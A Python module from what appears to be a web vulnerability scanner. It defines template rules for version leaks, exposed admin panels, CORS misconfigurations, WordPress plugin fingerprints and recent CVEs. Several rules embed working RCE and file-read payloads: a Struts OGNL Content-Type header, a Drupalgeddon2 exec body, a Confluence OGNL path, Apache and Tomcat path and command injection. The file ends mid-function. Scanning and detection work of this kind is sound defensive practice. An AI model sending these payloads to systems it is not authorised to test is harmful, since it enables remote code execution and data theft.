VULN_RULES_EXPOSURE = [_exposure_rule(p, n, s) for p, n, s in EXPOSURE_PATHS]


def _tpl(id_, name, severity, path, matchers, description, cve=None, source="exploit_template", **kw):
    r = {"id": id_, "name": name, "severity": severity, "path": path, "matchers_condition": "and",
         "matchers": matchers, "description": description + (f" [{cve}]" if cve else ""),
         "source": source}
    if cve:
        r["cve"] = cve
    r.update(kw)
    return r


def _st(*codes):
    return {"type": "status", "status": list(codes)}


def _w(*words, part="all", cond="or"):
    return {"type": "word", "part": part, "words": list(words), "condition": cond}


def _rx(*pats, part="all", cond="or"):
    return {"type": "regex", "part": part, "regex": list(pats), "condition": cond}


_RECENT = dict(source="recent_cve", usable=True, scrub_base=True, confidence="fingerprint")

VULN_RULES_TEMPLATES = [
    # ── version leaks ──
    _tpl("tpl-wp-feed-version", "WordPress {v} Detected", "info", "/feed/",
         [_st(200), _rx(r"<generator>https?://wordpress\.org/\?v=[\d.]+</generator>", part="body")],
         "WordPress version {v} identified via /feed/ generator tag. Check for known CVEs for this version.",
         source="version_detection", own_page_ok=True,
         extract={"regex": r"wordpress\.org/\?v=([\d.]+)", "part": "body"}),
    _tpl("tpl-wp-readme-version", "WordPress {v} Version Leak", "info", "/readme.html",
         [_st(200), _rx(r"[Vv]ersion\s+\d+\.\d+", part="body"), _w("wordpress", part="body")],
         "WordPress version {v} exposed in readme.html", source="version_detection",
         extract={"regex": r"[Vv]ersion\s+(\d+\.\d+(?:\.\d+)?)", "part": "body"}),
    _tpl("tpl-drupal-changelog", "Drupal {v} Changelog Exposed", "medium", "/CHANGELOG.txt",
         [_st(200), _w("Drupal", part="body")], "Drupal version {v} revealed via CHANGELOG.txt",
         extract={"regex": r"Drupal ([\d.]+)", "part": "body", "default": "unknown"}),
    _tpl("tpl-drupal-core-changelog", "Drupal {v} Core Changelog", "medium", "/core/CHANGELOG.txt",
         [_st(200), _w("Drupal", part="body")], "Drupal version {v} via core/CHANGELOG.txt",
         extract={"regex": r"Drupal ([\d.]+)", "part": "body", "default": "unknown"}),
    _tpl("tpl-joomla-manifest", "Joomla {v} Version Exposed", "medium", "/administrator/manifests/files/joomla.xml",
         [_st(200), _rx(r"<version>[\d.]+</version>", part="body")], "Joomla version {v} exposed in manifest file",
         extract={"regex": r"<version>([\d.]+)</version>", "part": "body"}, group="joomla-version"),
    _tpl("tpl-joomla-lang", "Joomla {v} Version Exposed", "medium", "/language/en-GB/en-GB.xml",
         [_st(200), _rx(r"<version>[\d.]+</version>", part="body")], "Joomla version {v} exposed in manifest file",
         extract={"regex": r"<version>([\d.]+)</version>", "part": "body"}, group="joomla-version"),
    _tpl("tpl-magento-version", "Magento Version Exposed", "medium", "/magento_version",
         [_st(200), _w("magento", part="body")], "Magento version info: {body100}"),
    _tpl("tpl-magento-release-notes", "Magento Release Notes Exposed", "medium", "/RELEASE_NOTES.txt",
         [_st(200), _w("Magento", part="body")], "Magento version leaked via RELEASE_NOTES.txt"),
    _tpl("tpl-laravel-ignition-health", "Laravel Ignition Health Check", "high", "/_ignition/health-check",
         [_st(200), _w("laravel", "ignition", part="body")], "Laravel Ignition debug endpoint is exposed"),
    _tpl("tpl-laravel-ignition-rce", "Laravel Ignition RCE Endpoint", "critical", "/_ignition/execute-solution",
         [_st(200, 405, 500), _w("ignition", part="body")],
         "Laravel Ignition /_ignition/execute-solution potentially exposed (CVE-2021-3129)", cve="CVE-2021-3129"),
    _tpl("tpl-spring-info", "Spring Boot /info Exposed (v{v})", "medium", "/info",
         [_st(200), _rx(r'^\s*\{', part="body"), _rx(r'"build"\s*:', r'spring', part="body")],
         "Spring Boot /info endpoint exposes version: {v}",
         extract={"regex": r'"version"\s*:\s*"([^"]+)"', "part": "body", "default": "unknown"}),
    _tpl("tpl-struts-webconsole", "Apache Struts Webconsole Exposed", "critical", "/struts/webconsole.html",
         [_st(200), _w("struts", "ognl", part="body")], "Apache Struts developer console is accessible"),
    # ── CVE checks ──
    _tpl("tpl-struts-ognl-rce", "Apache Struts RCE (CVE-2017-5638)", "critical", "/",
         [{"type": "status", "status": [400], "negative": True}, _rx(r"uid=\d+\(", part="body")],
         "Apache Struts Content-Type OGNL injection RCE confirmed", cve="CVE-2017-5638",
         headers={"Content-Type": "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#q=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec('id').getInputStream())).(#q)}"}),
    _tpl("tpl-apache-path-traversal", "Apache Path Traversal RCE (CVE-2021-41773)", "critical",
         "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
         [_st(200), _rx(r"root:.*:0:0:", part="body")], "Apache 2.4.49 path traversal - /etc/passwd readable",
         cve="CVE-2021-41773", raw=True),
    _tpl("tpl-log4j-java", "Log4j / Java Server Detected (CVE-2021-44228 Risk)", "high", "/",
         [_rx(r"(?im)^(server|x-powered-by):.*\b(java|spring|tomcat|jetty|wildfly|jboss)\b", part="header")],
         "Java-based server detected — verify Log4Shell (CVE-2021-44228) is patched", cve="CVE-2021-44228"),
    _tpl("tpl-php-fpm-rce", "PHP-FPM Nginx RCE (CVE-2019-11043)", "critical", "/index.php%0a",
         [_st(200), _rx(r"(?im)^content-type:.*php", part="header")], "PHP-FPM Nginx path info bug may allow RCE",
         cve="CVE-2019-11043"),
    _tpl("tpl-drupalgeddon2", "Drupalgeddon2 RCE (CVE-2018-7600)", "critical",
         "/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax",
         [_st(200, 500), _w("PWNED", "drupalgeddon", part="body")], "Drupal 6/7/8 remote code execution via form API",
         cve="CVE-2018-7600", method="POST", report_path="/user/register",
         headers={"Content-Type": "application/x-www-form-urlencoded"},
         body="form_id=user_register_form&_drupal_ajax=1&mail%5B%23post_render%5D%5B%5D=exec&mail%5B%23type%5D=markup&mail%5B%23markup%5D=echo+PWNED"),
    _tpl("tpl-weblogic-console-bypass", "Oracle WebLogic Console Bypass (CVE-2020-14882)", "critical",
         "/console/images/%252E%252E%252Fconsole.portal",
         [_st(200), _w("WebLogic", part="body")], "Oracle WebLogic Server unauthenticated admin console access",
         cve="CVE-2020-14882"),
    _tpl("tpl-confluence-ognl", "Confluence OGNL RCE (CVE-2022-26134)", "critical",
         "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/",
         [_st(200, 400), _w("Confluence", "Atlassian", part="body")], "Atlassian Confluence OGNL injection RCE",
         cve="CVE-2022-26134"),
    _tpl("tpl-confluence-26084", "Confluence Server Exposed (CVE-2021-26084 Risk)", "high",
         "/pages/doenterpagevariables.action",
         [_st(200, 302), _w("confluence", "atlassian", part="body")],
         "Confluence Server detected — check for CVE-2021-26084 OGNL injection", cve="CVE-2021-26084"),
    _tpl("tpl-tomcat-cgi-rce", "Tomcat CGI RCE (CVE-2019-0232)", "critical", "/cgi-bin/test.bat?&dir",
         [_st(200), _w("Directory of", "Volume in drive", part="body")], "Apache Tomcat CGI enableCmdLineArguments RCE",
         cve="CVE-2019-0232"),
    # ── unauthenticated admin APIs ──
    _tpl("tpl-jenkins-api", "Jenkins Unauthenticated API Access", "critical", "/jenkins/api/json",
         [_st(200), _w("hudson", "jenkins", part="body")],
         "Jenkins API accessible without authentication — full system compromise risk"),
    _tpl("tpl-jenkins-root-api", "Jenkins Root API Anonymous Access", "critical", "/api/json",
         [_st(200), _w("Jenkins", "hudson", part="body")], "Jenkins root API accessible without auth"),
    _tpl("tpl-grafana-health", "Grafana API Accessible (v{v})", "high", "/api/health",
         [_st(200), _rx(r'^\s*\{', part="body"), _rx(r'"database"\s*:', r'grafana', part="body")],
         "Grafana health endpoint accessible — version {v}",
         extract={"regex": r'"version"\s*:\s*"([^"]+)"', "part": "body", "default": "unknown"}),
    _tpl("tpl-kibana", "Kibana Dashboard Exposed", "high", "/app/kibana",
         [_st(200), _w("kibana", part="body")], "Kibana is accessible — may expose Elasticsearch data"),
    _tpl("tpl-elasticsearch", "Elasticsearch Exposed (v{v})", "critical", "/",
         [_st(200), _rx(r'"cluster_name"\s*:', part="body")],
         "Elasticsearch {v} cluster accessible without auth — full data exposure", port=9200, schemes=("http",),
         extract={"regex": r'"number"\s*:\s*"([^"]+)"', "part": "body", "default": "unknown"}),
    _tpl("tpl-mongo-express", "Mongo Express Exposed", "critical", "/db/admin/",
         [_st(200), _w("mongo", part="body")], "Mongo Express web interface is accessible — full database access"),
    _tpl("tpl-hadoop-yarn", "Hadoop YARN REST API Exposed", "critical", "/ws/v1/cluster/info",
         [_st(200), _w("hadoop", "yarn", "clusterInfo", part="body")],
         "Hadoop YARN ResourceManager API is accessible — potential RCE via app submission", schemes=("http",)),
    _tpl("tpl-consul-agent", "Consul Agent API Exposed", "critical", "/v1/agent/self",
         [_st(200), _w("consul", "NodeName", part="body")],
         "HashiCorp Consul agent API is accessible without authentication", schemes=("http",)),
    # ── misconfiguration ──
    _tpl("tpl-cors-wildcard-creds", "CORS Wildcard + Credentials (Critical)", "critical", "/api/",
         [_rx(r"(?im)^access-control-allow-origin:\s*\*\s*$", part="header"),
          _rx(r"(?im)^access-control-allow-credentials:\s*true", part="header")],
         "Access-Control-Allow-Origin: * with Credentials: true — authentication bypass risk",
         headers={"Origin": "https://evil.com"}, group="cors-api", root_ok=True),
    _tpl("tpl-cors-reflect", "CORS Arbitrary Origin Reflected", "high", "/api/",
         [_rx(r"(?im)^access-control-allow-origin:\s*https://evil\.com", part="header")],
         "CORS reflects arbitrary Origin: https://evil.com — potential credential theft",
         headers={"Origin": "https://evil.com"}, group="cors-api", root_ok=True),
    _tpl("tpl-http-trace", "HTTP TRACE Method Enabled", "medium", "/",
         [_st(200), _w("trace-test-kumo", part="body")],
         "TRACE method enabled — XST (Cross-Site Tracing) attack possible", method="TRACE",
         headers={"X-Custom-Header": "trace-test-kumo"}),
    _tpl("tpl-host-header-injection", "Host Header Injection", "high", "/",
         [_st(200), _w("kumo-evil.example", part="body")],
         "Server reflects arbitrary Host header value — password reset poisoning risk",
         headers={"Host": "kumo-evil.example"}),
    _tpl("tpl-werkzeug-console", "Werkzeug Debugger Console Exposed", "high", "/console",
         [_st(200), _w("Werkzeug Debugger", part="body"), _rx(r"EVALEX\s*=\s*true", r"CONSOLE_MODE\s*=\s*true", part="body")],
         "The Werkzeug interactive debugger is reachable (Flask or Werkzeug running with debug=True). It runs Python "
         "code once its PIN is known, and the PIN can often be derived from information the app leaks. Turn debug off "
         "in production", own_page_ok=True, root_ok=True),
    _tpl("tpl-clickjacking", "Clickjacking — No X-Frame-Options", "medium", "/",
         [_st(200), {"type": "regex", "part": "header", "regex": [r"(?im)^x-frame-options:", r"frame-ancestors"],
                     "negative": True}],
         "No X-Frame-Options or CSP frame-ancestors — site can be embedded in iframes"),
]

# WordPress plugins with a history of mass exploitation: the plugin's own
# readme.txt proves it is installed (a directory answer alone proves nothing).
_WP_PLUGIN_CHECKS = [
    ("all-in-one-seo-pack", "All-in-One SEO", "medium", "AIOSEO plugin detected — check for SQLi CVEs", "CVE-2022-0422"),
    ("contact-form-7", "Contact Form 7", "medium", "CF7 detected — check for file upload bypass", "CVE-2020-35489"),
    ("wp-file-manager", "WP File Manager", "critical", "WP File Manager plugin detected — unauthenticated file upload (CVE-2020-25213)", "CVE-2020-25213"),
    ("duplicator/installer", "Duplicator Installer", "critical", "Duplicator installer left accessible — info disclosure", "CVE-2020-11738"),
    ("woocommerce", "WooCommerce", "info", "WooCommerce detected — ensure updated to latest version", None),
    ("elementor", "Elementor", "info", "Elementor detected — check for stored XSS CVEs", None),
    ("revslider", "Revolution Slider", "critical", "Revolution Slider detected — LFI/arbitrary file read", "CVE-2014-9734"),
    ("gravityforms", "Gravity Forms", "medium", "Gravity Forms detected — check for unauthenticated file upload", None),
    ("backup-backup", "Backup Migration", "high", "Backup plugin detected — path traversal vulnerability", "CVE-2023-6553"),
    ("wp-automatic", "WP Automatic", "critical", "WP Automatic plugin detected — SQLi vulnerability", "CVE-2024-27956"),
    ("litespeed-cache", "LiteSpeed Cache", "high", "LiteSpeed Cache detected — unauthenticated account takeover", "CVE-2024-28000"),
    ("really-simple-ssl", "Really Simple SSL", "critical", "Really Simple SSL detected — auth bypass (2FA bypass)", "CVE-2024-10924"),
    ("the-events-calendar", "The Events Calendar", "medium", "Events Calendar detected — SQLi vulnerability", "CVE-2024-8275"),
    ("anti-spam", "Formidable Forms/Anti-Spam", "high", "Plugin detected — check for privilege escalation", None),
    ("wpforms-lite", "WPForms", "medium", "WPForms detected — check for email injection", None),
]
for _slug, _pname, _sev, _desc, _cve in _WP_PLUGIN_CHECKS:
    _base = f"/wp-content/plugins/{_slug}/"
    VULN_RULES_TEMPLATES.append(_tpl(
        f"tpl-wp-plugin-{_slug.replace('/', '-')}", f"{_pname} Plugin Detected", _sev, _base + "readme.txt",
        [_st(200), {"type": "dsl", "dsl": ["not_html"]},
         _rx(r"(?i)(stable tag:|=== .+ ===|contributors:|plugin name:)", part="body")],
        _desc, cve=_cve, source="wp_plugin_cve", group=f"wp-plugin-{_slug}", report_path=_base))
    VULN_RULES_TEMPLATES.append(_tpl(
        f"tpl-wp-plugin-{_slug.replace('/', '-')}-index", f"{_pname} Plugin Detected", _sev, _base,
        [_st(200), _rx(r"(?i)index of .*/wp-content/plugins", part="body")],
        _desc, cve=_cve, source="wp_plugin_cve", group=f"wp-plugin-{_slug}"))

# ── recent, actively exploited CVEs (2024-2026): fingerprint the product ──
VULN_RULES_TEMPLATES += [
    _tpl("rc-cpanel-2083", "cPanel Login Panel Exposed", "high", "/login/",
         [_w("cpsrvd", "cpanel", "whostmgr", "whm login")],
         "cPanel exposed on port 2083. All builds after 11.40 are affected by a pre-auth authentication bypass "
         "actively exploited in the wild — verify the host runs a patched cPanel build (>= 11.130 / 110.0.114 for EOL OSes)",
         cve="CVE-2026-41940", port=2083, schemes=("https",), group="cpanel-login", **{**_RECENT, "usable": False}),
    _tpl("rc-cpanel-2087", "WHM Login Panel Exposed", "high", "/login/",
         [_w("cpsrvd", "cpanel", "whostmgr", "whm login")],
         "WHM exposed on port 2087. All builds after 11.40 are affected by a pre-auth authentication bypass "
         "actively exploited in the wild — verify the host runs a patched cPanel build (>= 11.130 / 110.0.114 for EOL OSes)",
         cve="CVE-2026-41940", port=2087, schemes=("https",), group="cpanel-login", **{**_RECENT, "usable": False}),
    _tpl("rc-fortiweb", "FortiWeb Management Exposed", "high", "/remote/login", [_w("fortiweb")],
         "FortiWeb interface exposed. Verify patch for the actively-exploited authentication bypass / path traversal (CISA KEV)",
         cve="CVE-2025-64446", group="fortinet", **_RECENT),
    _tpl("rc-fortinet", "Fortinet Portal Exposed", "medium", "/remote/login", [_w("fortigate", "fortios", "fortinet")],
         "Fortinet SSL-VPN / management portal exposed. Review against recent FortiOS KEVs and confirm current firmware",
         group="fortinet", **_RECENT),
    _tpl("rc-fortiweb-login", "FortiWeb Management Exposed", "high", "/login", [_w("fortiweb")],
         "FortiWeb interface exposed. Verify patch for the actively-exploited authentication bypass / path traversal (CISA KEV)",
         cve="CVE-2025-64446", group="fortinet", **_RECENT),
    _tpl("rc-fortinet-login", "Fortinet Portal Exposed", "medium", "/login", [_w("fortigate", "fortios", "fortinet")],
         "Fortinet SSL-VPN / management portal exposed. Review against recent FortiOS KEVs and confirm current firmware",
         group="fortinet", **_RECENT),
    _tpl("rc-ivanti-epmm", "Ivanti EPMM (MobileIron) Exposed", "high", "/mifs/login.jsp",
         [_w("ivanti", "mobileiron")],
         "Ivanti EPMM (MobileIron) endpoint reachable. Verify patch level — recent Ivanti RCE/auth chains are on CISA KEV",
         cve="CVE-2025-4427", group="ivanti", **_RECENT),
    _tpl("rc-ivanti-ics", "Ivanti Connect Secure Exposed", "high", "/dana-na/auth/url_default/welcome.cgi",
         [_w("ivanti", "pulse secure", "connect secure")],
         "Ivanti Connect Secure endpoint reachable. Verify patch level — recent Ivanti RCE/auth chains are on CISA KEV",
         cve="CVE-2025-22457", group="ivanti", **_RECENT),
    _tpl("rc-paloalto-gp", "Palo Alto PAN-OS / GlobalProtect Exposed", "high", "/global-protect/login.esp",
         [_w("globalprotect", "pan-os", "palo alto")],
         "PAN-OS management / GlobalProtect portal exposed. Verify patch for the management-interface authentication bypass (CISA KEV)",
         cve="CVE-2025-0108", group="paloalto", **_RECENT),
    _tpl("rc-paloalto-mgmt", "Palo Alto PAN-OS / GlobalProtect Exposed", "high", "/php/login.php",
         [_w("globalprotect", "pan-os", "palo alto")],
         "PAN-OS management / GlobalProtect portal exposed. Verify patch for the management-interface authentication bypass (CISA KEV)",
         cve="CVE-2025-0108", group="paloalto", **_RECENT),
    _tpl("rc-crushftp", "CrushFTP Web Interface Exposed", "high", "/WebInterface/login.html", [_w("crushftp")],
         "CrushFTP admin interface exposed. Verify patch for the unauthenticated auth-bypass / account-takeover flaw (CISA KEV)",
         cve="CVE-2025-31161", **_RECENT),
    _tpl("rc-craftcms", "Craft CMS Detected", "high", "/", [_w("craft cms", "craftcms", part="header")],
         "Craft CMS fingerprinted via headers. Verify patch for the unauthenticated RCE in the asset-transform / image endpoint",
         cve="CVE-2025-32432", source="recent_cve", confidence="fingerprint"),
    _tpl("rc-sap-netweaver", "SAP NetWeaver Visual Composer Endpoint Exposed", "critical",
         "/developmentserver/metadatauploader",
         [_st(200, 405), _w("netweaver", "visual composer", "com.sap", "sap ")],
         "The Visual Composer metadata-uploader endpoint is reachable. This is the vector for an unauthenticated "
         "file-upload RCE actively exploited in the wild (CISA KEV) — confirm the SAP note is applied",
         cve="CVE-2025-31324", **_RECENT),
    _tpl("rc-tomcat", "Apache Tomcat Detected ({v})", "medium", "/docs/",
         [_w("Apache Tomcat", "Apache-Coyote")],
         "Tomcat fingerprinted. If the default servlet allows writes, versions before 9.0.99 / 10.1.35 / 11.0.3 "
         "are vulnerable to a partial-PUT deserialization RCE", cve="CVE-2025-24813",
         extract={"regex": r"Apache Tomcat/?[ ]?([\d.]+)", "part": "all", "default": "unknown"},
         source="recent_cve", confidence="fingerprint"),
    _tpl("rc-roundcube-changelog", "Roundcube Webmail Detected ({v})", "high", "/CHANGELOG.md", [_w("roundcube")],
         "Roundcube fingerprinted. Versions before 1.5.10 / 1.6.11 are vulnerable to a post-auth object-injection RCE — verify patch level",
         cve="CVE-2025-49113", group="roundcube",
         extract={"regex": r"([\d]+\.[\d]+\.[\d]+)", "part": "body", "default": "unknown"}, **_RECENT),
    _tpl("rc-roundcube-home", "Roundcube Webmail Detected ({v})", "high", "/", [_w("roundcube")],
         "Roundcube fingerprinted. Versions before 1.5.10 / 1.6.11 are vulnerable to a post-auth object-injection RCE — verify patch level",
         cve="CVE-2025-49113", group="roundcube",
         extract={"regex": r"([\d]+\.[\d]+\.[\d]+)", "part": "body", "default": "unknown"},
         source="recent_cve", scrub_base=True, confidence="fingerprint"),
    _tpl("rc-php-cgi-windows", "PHP {v} on Windows", "medium", "/",
         [_rx(r"PHP/[\d.]+", part="header"), _rx(r"(?i)win|microsoft-iis", part="header")],
         "PHP on a Windows stack. If PHP runs in CGI mode, it may be vulnerable to the argument-injection RCE (CISA KEV) — verify configuration and patch",
         cve="CVE-2024-4577", extract={"regex": r"PHP/([\d.]+)", "part": "header"},
         source="recent_cve", confidence="fingerprint"),
    _tpl("rc-aem-clientlibs", "Adobe Experience Manager Exposed", "high", "/etc.clientlibs/",
         [_w("adobe experience manager", "granite.csrf", "cq-editor", "day-servlet", "/libs/granite", "adobedtm")],
         "AEM fingerprinted. Verify patch for the AEM Forms misconfiguration / deserialization chain (CISA KEV)",
         cve="CVE-2025-54253", group="aem", **_RECENT),
    _tpl("rc-aem-console", "Adobe Experience Manager Exposed", "high", "/system/console",
         [_w("adobe experience manager", "granite.csrf", "cq-editor", "day-servlet", "/libs/granite", "adobedtm")],
         "AEM fingerprinted. Verify patch for the AEM Forms misconfiguration / deserialization chain (CISA KEV)",
         cve="CVE-2025-54253", group="aem", **_RECENT),
    _tpl("rc-aem-login", "Adobe Experience Manager Exposed", "high", "/libs/granite/core/content/login.html",
         [_w("adobe experience manager", "granite.csrf", "cq-editor", "day-servlet", "/libs/granite", "adobedtm")],
         "AEM fingerprinted. Verify patch for the AEM Forms misconfiguration / deserialization chain (CISA KEV)",
         cve="CVE-2025-54253", group="aem", **_RECENT),
    _tpl("rc-oracle-ebs", "Oracle E-Business Suite Exposed", "critical", "/OA_HTML/AppsLogin",
         [_st(200, 302), _w("e-business suite", "oracle applications", "oracle e-business")],
         "Oracle EBS login exposed. Verify the October 2025 emergency patch for the unauthenticated RCE actively exploited in the wild (CISA KEV)",
         cve="CVE-2025-61882", group="oracle-ebs", **_RECENT),
    _tpl("rc-oracle-ebs-local", "Oracle E-Business Suite Exposed", "critical", "/OA_HTML/AppsLocalLogin.jsp",
         [_st(200, 302), _w("e-business suite", "oracle applications", "oracle e-business")],
         "Oracle EBS login exposed. Verify the October 2025 emergency patch for the unauthenticated RCE actively exploited in the wild (CISA KEV)",
         cve="CVE-2025-61882", group="oracle-ebs", **_RECENT),
    _tpl("rc-jenkins-version-login", "Jenkins Detected ({v})", "medium", "/login",
         [_rx(r"(?im)^x-jenkins:\s*[\d.]+", part="header")],
         "Jenkins version leaked via X-Jenkins header. Correlate against advisories — e.g. CVE-2024-23897 (arbitrary file read) affects older LTS lines",
         group="jenkins-version", extract={"regex": r"(?im)^x-jenkins:\s*([\d.]+)", "part": "header"},
         source="recent_cve", confidence="fingerprint"),
    _tpl("rc-jenkins-version-home", "Jenkins Detected ({v})", "medium", "/",
         [_rx(r"(?im)^x-jenkins:\s*[\d.]+", part="header")],
         "Jenkins version leaked via X-Jenkins header. Correlate against advisories — e.g. CVE-2024-23897 (arbitrary file read) affects older LTS lines",
         group="jenkins-version", extract={"regex": r"(?im)^x-jenkins:\s*([\d.]+)", "part": "header"},
         source="recent_cve", confidence="fingerprint"),
    _tpl("rc-grafana-version", "Grafana Detected ({v})", "low", "/api/health",
         [_st(200), _rx(r'"version"\s*:\s*"[\d.]+"', part="body"), _rx(r'"database"\s*:', r"grafana", part="body")],
         "Grafana version exposed via /api/health. Correlate against advisories (e.g. CVE-2021-43798 path traversal on older builds)",
         extract={"regex": r'"version"\s*:\s*"([\d.]+)"', "part": "body"}, source="recent_cve", confidence="fingerprint"),
    _tpl("rc-vite-dev", "Vite Dev Server Exposed", "high", "/@vite/client",
         [_st(200), _w("vite", part="body"), _w("hmr", "createhotcontext", "__vite", part="body")],
         "A Vite development server is exposed publicly. Dev servers before the fix are vulnerable to arbitrary file read "
         "via crafted query strings — it should never be internet-facing", cve="CVE-2025-30208", **_RECENT),
    _tpl("rc-langflow-version", "Langflow Exposed", "critical", "/api/v1/version", [_w("langflow")],
         "Langflow instance exposed. Versions before 1.3.0 have an unauthenticated code-execution flaw in the /validate/code endpoint (CISA KEV)",
         cve="CVE-2025-3248", group="langflow", **_RECENT),
    _tpl("rc-langflow-health", "Langflow Exposed", "critical", "/health", [_w("langflow")],
         "Langflow instance exposed. Versions before 1.3.0 have an unauthenticated code-execution flaw in the /validate/code endpoint (CISA KEV)",
         cve="CVE-2025-3248", group="langflow", **_RECENT),
    _tpl("rc-wazuh", "Wazuh Dashboard Exposed", "high", "/app/wazuh",
         [_w("wazuh"), _w("kibana", "opensearch", "elastic", "wazuh-app", "wzd", "security information")],
         "Wazuh fingerprinted. Versions 4.4.0–4.9.0 are affected by an unsafe deserialization RCE in the server API — verify patch level",
         cve="CVE-2025-24016", **_RECENT),
]


_ALPN_CACHE = {}


def _supports_alpn(host, port=443, proto="h2", timeout=6):
    """True if a TLS handshake offering `proto` gets it accepted."""
    key = (host, port, proto)
    if key in _ALPN_CACHE:
        return _ALPN_CACHE[key]
    ok = False
    try:
        h = host.split(":")[0]
        p = int(host.split(":")[1]) if ":" in host else port
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols([proto, "http/1.1"])
        with socket.create_connection((h, p), timeout=timeout) as s:
            with ctx.wrap_socket(s, server_hostname=h) as t:
                ok = t.selected_alpn_protocol() == proto
    except Exception:
        ok = False
    _ALPN_CACHE[key] = ok
    return ok


def _all_vuln_rules():
    """Every rule in the playbook. Rule ids are unique; paths may repeat."""
    # The 2Shell rules (React2Shell, NGINX2Root, vBulletin2Shell, PHP2Shell)
    # run in the 2shell module, so the scanner doesn't report them twice.
    return [r for r in VULN_RULES + VULN_RULES_EXTENDED + VULN_RULES_URL_ONLY
            + VULN_RULES_EXPOSURE + VULN_RULES_TEMPLATES
            if r["id"] not in _TWO_SHELL_RULE_IDS]


def _rule_request_key(rule):
    """
    What a rule sends: method, path, port, headers, body.

    Rules that send the same request share one response. Before this, rules
    were de-duplicated by path alone, so an extended rule whose path matched a
    hand-written one never ran at all (eight of them, git-config-detect and
    laravel-debug-enabled among them), and three rules on "/" each fetched the
    homepage separately.
    """
    return (rule.get("method", "GET").upper(), rule["path"], rule.get("port"),
            tuple(sorted((rule.get("headers") or {}).items())), rule.get("body") or "",
            bool(rule.get("follow_redirects")), tuple(rule.get("schemes") or ("https", "http")),
            bool(rule.get("raw")))


def _raw_request(method, url, headers=None, body=None, timeout=6, follow=False):
    """Send a request with the path exactly as written (no dot-segment or %2e normalising)."""
    s = requests.Session()
    try:
        kw = {"timeout": timeout, "verify": False}
        _apply_network_options(url, kw)
        prep = requests.Request(method, url.split("?")[0].rsplit("/", 1)[0] + "/x",
                                headers=headers or {}, data=body or None).prepare()
        prep.url = url
        return s.send(prep, allow_redirects=follow, **kw)
    finally:
        s.close()


def _fill(text, v=None, r=None):
    """Fill {v}, {size}, {status} and {body100} in a rule's name or description."""
    text = text or ""
    if "{" not in text:
        return text
    try:
        size = len(r.content) if r is not None else ""
        body = (r.text or "")[:100] if r is not None else ""
    except Exception:
        size, body = "", ""
    return (text.replace("{v}", str(v if v is not None else "unknown"))
                .replace("{size}", str(size))
                .replace("{status}", str(getattr(r, "status_code", "")))
                .replace("{body100}", body))


def _run_vuln_rules(domain, base_sigs=None, timeout=7, brand=None, severities=None,
                    rules=None, stats=None, bypass_budget=None):
    """
    Execute the rule playbook against a target, nuclei-style.

    Every rule requires product + vulnerability evidence, so a generic
    catch-all/soft-404 page cannot satisfy it. Rules are grouped by the request
    they send and each request is made once. `severities` limits the run (the
    surface sweep uses critical/high only); `stats` receives the true counts;
    `bypass_budget` ([n]) lets blocked exposure paths try n 403 bypasses.
    """
    if not HAS_REQUESTS:
        return []
    import re as _re
    H = {"User-Agent": DEFAULT_UA, "Accept": "*/*"}
    findings = []
    _lk = threading.Lock()
    host_only = domain.split(":")[0]

    pool = rules if rules is not None else _all_vuln_rules()
    if severities:
        pool = [r for r in pool if r.get("severity") in severities]
    order = {id(r): n for n, r in enumerate(pool)}
    groups = {}
    for r in pool:
        groups.setdefault(_rule_request_key(r), []).append(r)
    if stats is not None:
        stats["rules"] = len(pool)
        stats["requests"] = len(groups)

    # the homepage, for rules that must not accept "the homepage again"
    _home = {}
    _home_lock = threading.Lock()

    def homepage():
        with _home_lock:
            if "r" not in _home:
                _home["r"] = None
                for sch in ("https", "http"):
                    try:
                        _home["r"] = requests.get(f"{sch}://{domain}/", headers=H, timeout=8,
                                                  verify=False, allow_redirects=True)
                        break
                    except Exception:
                        continue
            return _home["r"]

    def same_as_home(r):
        hp = homepage()
        try:
            if hp is None or r.status_code != 200:
                return False
            a, b = (r.text or "")[:1500], (hp.text or "")[:1500]
            if a and a == b:
                return True
            # close in size is not enough on small pages: the title must match too
            n, hn = len(r.content), len(hp.content)
            return abs(n - hn) <= max(64, hn * 0.02) and _page_title(r) == _page_title(hp)
        except Exception:
            return False

    def usable(r):
        try:
            return (r.status_code < 500 and r.status_code not in (404, 410)
                    and len(r.content) >= 40 and not same_as_home(r))
        except Exception:
            return False

    def scrub_for(rule):
        sc = _rule_scrub(rule, domain)
        if rule.get("usable"):
            # fingerprint rules: the requested path is never evidence, even when
            # it contains a product token ("/libs/granite" in an AEM path is
            # echoed back by every 404 page that repeats the URL)
            from urllib.parse import quote as _q
            p = rule.get("path", "")
            sc = set(sc) | {x for x in (p, _q(p), p.lower()) if len(x) >= 5}
        if rule.get("scrub_base"):
            base = host_only.split(".")[0]
            if len(base) >= 3 and not base.replace(".", "").isdigit():
                ev = " ".join(str(w).lower() for m in rule.get("matchers", []) for w in (m.get("words") or []))
                if base.lower() not in ev:
                    sc = set(sc) | {base}
        return sc

    def make(rule, r, url, path, method, port, v=None, **over):
        f = {
            "name": _fill(rule["name"], v, r),
            "severity": rule["severity"],
            "path": rule.get("report_path", path),
            "url": url,
            "status": r.status_code,
            "size": len(r.content),
            "description": _fill(rule.get("description", ""), v, r),
            "rule_id": rule["id"],
            "source": rule.get("source", "rule_playbook"),
            # "confirmed" means the response itself carried the evidence. A
            # version rule only compared a number the server advertised, which
            # a backported distro patch can leave stale, so it says so.
            "confidence": rule.get("confidence", "confirmed"),
        }
        if rule.get("cve"):
            f["cve"] = rule["cve"]
        if method != "GET":
            f["method"] = method
        if port:
            f["port"] = port
        if rule.get("fp"):
            f["body_fp"] = _body_fp(r, path)
        if rule.get("group"):
            f["_group"] = rule["group"]
            f["_order"] = order.get(id(rule), 0)
        f.update(over)
        return f

    def blocked(rule, r, url, path, method, port, base_url, scrub):
